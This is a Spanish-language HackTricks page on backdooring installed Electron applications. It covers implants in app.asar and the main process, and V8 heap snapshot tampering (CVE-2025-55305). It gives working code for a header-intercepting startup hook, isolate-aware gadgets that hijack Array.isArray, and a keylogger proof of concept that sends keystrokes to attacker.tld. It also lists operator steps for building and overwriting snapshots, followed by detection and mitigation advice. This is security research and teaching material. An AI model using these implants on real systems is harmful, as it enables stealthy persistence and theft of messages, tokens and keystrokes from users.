# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Inyección local de código en Electron y manipulación de instantáneas

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Inyección local de código en Electron

Si puedes modificar o instrumentar una aplicación Electron instalada localmente, quizá puedas hacer que ejecute JavaScript arbitrario. Consulta:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Para obtener información sobre una superficie de depuración local de Node Inspector o Chromium DevTools, consulta [Abuso de la depuración de Node Inspector/CEF](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Posexplotación: implantes en ASAR/proceso principal

Si obtienes **acceso de escritura** al directorio de recursos de una aplicación Electron, una técnica de posexplotación muy práctica consiste en **modificar `app.asar`** (o el punto de entrada JS que carga) y esperar a que el usuario vuelva a iniciar la aplicación. A diferencia de un XSS limitado al proceso de renderizado, el código cargado desde el **proceso principal** se ejecuta en el **entorno de ejecución de Node.js** de la aplicación, por lo que normalmente puede acceder al **sistema de archivos**, ejecutar comandos, interceptar las API de Electron, e inspeccionar el estado autenticado de la aplicación.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Flujo de trabajo habitual:

1. Extrae `app.asar` e identifica el archivo de inicio real a partir de `package.json` (`main`) o de la lógica de inicio existente.
2. Añade un pequeño cargador en el **proceso principal** (o un hook de precarga/proceso principal) y vuelve a empaquetar el archivo.
3. Espera a que la aplicación se inicie de nuevo y usa el implante para capturar datos en tiempo de ejecución después de que el usuario desbloquee o se autentique en la aplicación de escritorio.

Ejemplo mínimo de modificación del código de inicio:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Implicaciones prácticas:

- **Robo de datos del cliente de confianza**: una vez que la aplicación de escritorio descifra o carga los datos del usuario, el implante puede leerlos desde el entorno de ejecución. Por eso, los **clientes de mensajería con cifrado de extremo a extremo (E2EE)** (Signal/Slack/Mattermost) y los **gestores de bóvedas/secretos** siguen siendo objetivos interesantes en el endpoint.
- **Abuso de sesiones/tokens**: los implantes de Electron pueden robar cookies de la aplicación, tokens bearer, encabezados de solicitudes, archivos del espacio de trabajo o credenciales de repositorios a los que tenga acceso el cliente en ejecución (por ejemplo, extensiones autenticadas de VS Code o integraciones de Git).
- **Pivotaje en el contexto de la víctima**: una aplicación modificada puede usar la estación de trabajo de la víctima como proxy para las solicitudes, reutilizando la IP, la huella TLS y la sesión de la aplicación de la víctima en lugar de limitarse a exfiltrar tokens sin procesar.

> [!NOTE]
> Si el objetivo habilita **la integridad de ASAR** / **OnlyLoadAppFromAsar** o los **fusibles** de Electron con seguridad reforzada, quizá necesites otra técnica local para cargar código (por ejemplo, abuso de fusibles o manipulación de instantáneas). Consulta la página de inyección específica de macOS para ver más opciones de implantes locales y detalles sobre los fusibles.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Puerta trasera local mediante manipulación de instantáneas del montón de V8 (Electron/Chromium) – CVE-2025-55305

Las aplicaciones basadas en Electron y Chromium deserializan al iniciarse una instantánea precompilada del montón de V8 (`v8_context_snapshot.bin` y, opcionalmente, `browser_v8_context_snapshot.bin`) para inicializar cada isolate de V8 (principal, precarga y renderizado). Históricamente, los fusibles de integridad de Electron no consideraban estas instantáneas contenido ejecutable, por lo que eludían tanto la aplicación de la integridad basada en fusibles como las comprobaciones de firma de código del sistema operativo. Por consiguiente, reemplazar la instantánea en una instalación con permisos de escritura para el usuario permitía ejecutar código de forma sigilosa y persistente dentro de la aplicación, sin modificar los binarios firmados ni el archivo ASAR.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Puntos clave

- Brecha de integridad: `EnableEmbeddedAsarIntegrityValidation` y `OnlyLoadAppFromAsar` validan el JavaScript de la aplicación dentro del ASAR, pero no cubrían las instantáneas del montón de V8 (CVE-2025-55305). Chromium tampoco comprueba la integridad de las instantáneas.<sup>[[3]](#references)[[4]](#references)</sup>
- Requisitos previos del ataque: escritura local de archivos en el directorio de instalación de la aplicación. Esto es común en sistemas donde las aplicaciones Electron o los navegadores Chromium se instalan en rutas en las que el usuario puede escribir (p. ej., %AppData%\Local en Windows; /Applications, con ciertas salvedades, en macOS).
- Efecto: ejecución fiable de JavaScript del atacante en cualquier isolate mediante la sustitución de un elemento integrado de uso frecuente (un «gadget»), lo que permite la persistencia y la evasión de la verificación de firma de código.
- Superficie afectada: aplicaciones Electron (incluso con los fuses habilitados) y navegadores basados en Chromium que cargan snapshots desde ubicaciones en las que el usuario puede escribir.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Generar un snapshot malicioso sin compilar Chromium

- Usa el paquete precompilado `electron-mksnapshot` para compilar una carga útil JS en un snapshot y sobrescribir el archivo `v8_context_snapshot.bin` de la aplicación.<sup>[[5]](#references)[[6]](#references)</sup>

Carga útil mínima que genera una excepción al llamar a `Array.isArray`:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Enrutamiento de la carga útil según el isolate (ejecutar código distinto en el proceso principal y en el renderer)

- Detección del proceso principal: en el isolate del proceso principal están presentes globales exclusivos de Node, como `process.pid`, `process.binding()` o `process.dlopen`.
- Detección del navegador/renderer: los globales exclusivos del navegador, como `alert`, están disponibles al ejecutarse en el contexto de un documento.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Ejemplo de gadget que sondea una vez las capacidades de Node en el proceso principal

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>Prueba de concepto de robo de datos en el contexto del renderer/navegador (p. ej., Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Flujo de trabajo del operador

1) Escribe `payload.js` para sustituir un elemento integrado común (p. ej., `Array.isArray`) y, opcionalmente, ramificar la ejecución según el isolate.
2) Compila el snapshot sin el código fuente de Chromium, usando una versión principal de `electron-mksnapshot` que coincida con la versión principal de Electron del objetivo:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Sobrescribe los archivos de snapshot de la aplicación objetivo según la configuración del fuse:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (usado por los procesos que no son el principal y por el proceso principal, salvo que esté habilitado el fuse de snapshot independiente del navegador)
   - `browser_v8_context_snapshot.bin` (usado por el proceso principal cuando está habilitado `LoadBrowserProcessSpecificV8Snapshot`)
4) Inicia la aplicación; el gadget se ejecuta cada vez que se usa el elemento integrado elegido.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Notas y consideraciones

- Elusión de la integridad/firma: los archivos de snapshot no se consideran ejecutables nativos en las comprobaciones de firma de código y, históricamente, no estaban cubiertos por los fuses de Electron ni por los controles de integridad de Chromium.
- Persistencia: sustituir el snapshot en una instalación en la que el usuario puede escribir suele sobrevivir a los reinicios de la aplicación y parecer una aplicación legítima firmada.
- Navegadores Chromium: el mismo concepto de manipulación se aplica a Chrome y sus derivados instalados en ubicaciones en las que el usuario puede escribir. Chrome cuenta con otras medidas de mitigación de integridad, pero excluye explícitamente los ataques realizados físicamente en el equipo local de su modelo de amenazas.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Detección y mitigaciones

- Trata los snapshots como contenido ejecutable e inclúyelos en la aplicación de controles de integridad (corrección de CVE-2025-55305).
- Prefiere ubicaciones de instalación en las que solo los administradores puedan escribir; establece una línea base y supervisa los hashes de `v8_context_snapshot.bin` y `browser_v8_context_snapshot.bin`.
- Detecta la manipulación de funciones integradas durante el inicio y los cambios inesperados en las instantáneas; genera una alerta cuando las instantáneas deserializadas no coincidan con los valores esperados.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [JS-Tap v3: explotación posterior en el endpoint con implantes de JavaScript](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Cómo eludir las comprobaciones de integridad del código para instalar puertas traseras locales en Signal, 1Password, Slack y más](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Fusibles de Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Integridad de ASAR en Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [Instantáneas de inicio personalizadas de V8](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: desactivar la carga de código sin firmar (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Preguntas frecuentes sobre seguridad de Chrome: los ataques con acceso físico local quedan fuera del alcance](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
